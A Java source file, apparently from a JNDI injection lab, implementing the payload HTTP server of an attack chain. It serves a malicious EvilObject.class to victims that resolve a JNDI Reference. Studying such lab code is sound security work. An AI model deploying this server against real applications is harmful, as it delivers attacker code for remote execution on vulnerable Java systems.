package com.jndilab.attack;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;

import java.io.IOException;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;

/**
 * Minimal HTTP server that serves the EvilObject.class file.
 * This is the "remote codebase" that the victim will download the
 * malicious class from when it receives a JNDI Reference pointing here.
 */
public class HttpServer {

    private final int port;
    private final String classFilePath;
    private com.sun.net.httpserver.HttpServer server;

    public HttpServer(int port, String classFilePath) {
        this.port = port;
        this.classFilePath = classFilePath;
    }

    public void start() throws IOException {
        server = com.sun.net.httpserver.HttpServer.create(new InetSocketAddress(port), 0);
        server.createContext("/", new PayloadHandler());
        server.setExecutor(null);
        server.start();
        System.out.println("[HTTP] Payload server started on port " + port);
        System.out.println("[HTTP] Serving: http://localhost:" + port + "/EvilObject.class");
    }

    public void stop() {
        if (server != null) {
            server.stop(0);
        }
    }

    public int getPort() { return port; }

    private class PayloadHandler implements HttpHandler {
        @Override
        public void handle(HttpExchange exchange) throws IOException {
            String path = exchange.getRequestURI().getPath();
            System.out.println("[HTTP] Request: " + path);

            Path file = Paths.get(classFilePath);
            if (!Files.exists(file)) {
                // Try target/classes as fallback
                file = Paths.get(classFilePath.replace("target", "attack-server/target"));
            }
            if (!Files.exists(file)) {
                String resp = "404 Not Found";
                exchange.sendResponseHeaders(404, resp.length());
                OutputStream os = exchange.getResponseBody();
                os.write(resp.getBytes());
                os.close();
                return;
            }

            byte[] bytes = Files.readAllBytes(file);
            exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
            exchange.sendResponseHeaders(200, bytes.length);
            OutputStream os = exchange.getResponseBody();
            os.write(bytes);
            os.close();
            System.out.println("[HTTP] Served " + bytes.length + " bytes");
        }
    }
}
